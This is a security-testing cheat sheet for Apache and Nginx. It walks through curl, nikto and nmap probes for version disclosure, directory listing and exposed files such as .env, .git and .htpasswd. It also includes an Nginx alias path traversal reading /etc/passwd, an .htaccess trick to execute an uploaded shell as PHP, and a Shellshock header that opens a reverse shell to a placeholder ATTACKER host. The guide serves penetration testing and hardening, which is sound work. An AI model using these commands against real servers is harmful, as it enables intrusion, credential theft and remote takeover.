# 🌐 Apache / Nginx Security Testing

## Overview

Web server misconfigurations can expose sensitive files, allow directory listing, enable server-side code execution, or bypass access controls.

---

## Version Disclosure

```bash
curl -I http://target.com/
# Look for: Server: Apache/2.4.49
# Check that version against CVE database

# Nikto scan
nikto -h http://target.com/

# Nmap
nmap -sV -p80,443 target.com
```

---

## Directory Listing

```bash
# Test common paths
curl http://target.com/uploads/
curl http://target.com/files/
curl http://target.com/backup/
curl http://target.com/logs/

# Response: <title>Index of /uploads</title> → directory listing enabled
```

---

## Nginx Alias Traversal (Path Traversal)

Misconfigured aliases:

```nginx
# Vulnerable nginx config:
location /files {
    alias /var/www/files/;
}
```

```bash
# Exploit: access files outside the alias directory
curl http://target.com/files../etc/passwd
curl http://target.com/files../../../etc/passwd
```

---

## Apache .htaccess Bypass

```bash
# .htaccess files restrict access
# Try uploading a malicious .htaccess if file upload exists
echo "AddType application/x-httpd-php .jpg" > .htaccess
# Then upload shell.jpg → it executes as PHP
```

---

## Common Sensitive Files

```bash
curl http://target.com/.htaccess
curl http://target.com/.htpasswd
curl http://target.com/server-status         # Apache mod_status
curl http://target.com/server-info           # Apache mod_info
curl http://target.com/nginx_status          # Nginx stub_status
curl http://target.com/phpinfo.php
curl http://target.com/info.php
curl http://target.com/test.php
curl http://target.com/wp-config.php.bak
curl http://target.com/config.php.bak
curl http://target.com/.git/HEAD            # Exposed .git
curl http://target.com/.env
```

---

## Apache mod_status Exposure

```bash
# If exposed, reveals all current connections, workers, and IPs
curl http://target.com/server-status?auto

# Nikto checks this automatically
```

---

## CGI-bin Exploitation

```bash
# If CGI scripts are enabled
curl http://target.com/cgi-bin/test.cgi
# Try shellshock if running old bash
curl -H 'User-Agent: () { :; }; echo; /bin/bash -i >& /dev/tcp/ATTACKER/4444 0>&1' \
     http://target.com/cgi-bin/script.sh
```

---

## Checklist

- [ ] Get server version from headers
- [ ] Test for directory listing on common paths
- [ ] Check Nginx alias traversal
- [ ] Look for exposed `.git`, `.env`, phpinfo, server-status
- [ ] Test for `.htaccess` / `.htpasswd` access
- [ ] Run nikto for automated checks
- [ ] Test if CGI is enabled and vulnerable to Shellshock
- [ ] Check for SSL/TLS vulnerabilities with `testssl.sh`

---

## References

- [HackTricks - Web Server Vulnerabilities](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web)
- [Nginx Alias Traversal (Orange Tsai)](https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf)
- [Apache Security Docs](https://httpd.apache.org/docs/2.4/misc/security_tips.html)
